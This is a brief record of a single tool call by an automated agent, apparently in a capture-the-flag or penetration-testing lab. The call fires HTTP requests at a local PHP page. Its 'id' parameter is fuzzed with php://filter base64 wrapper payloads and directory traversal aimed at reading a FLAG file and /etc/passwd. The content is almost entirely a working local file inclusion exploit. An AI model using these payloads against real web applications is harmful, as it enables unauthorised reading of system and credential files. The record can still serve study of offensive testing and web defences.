# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":3,"fuzztag":true,"max-requests":3,"query":{"id":"{{list::row(php://filter/read=convert.base64-encode/resource=../../../../FLAG|php://filter/read=convert.base64-encode/resource=../../../../etc/passwd|php://filter/read=convert.base64-encode/resource=../../../../../../FLAG)}}"},"url":"http://127.0.0.1:32857/post.php"},"identifier":"lfi_filter_no_suffix"}
```

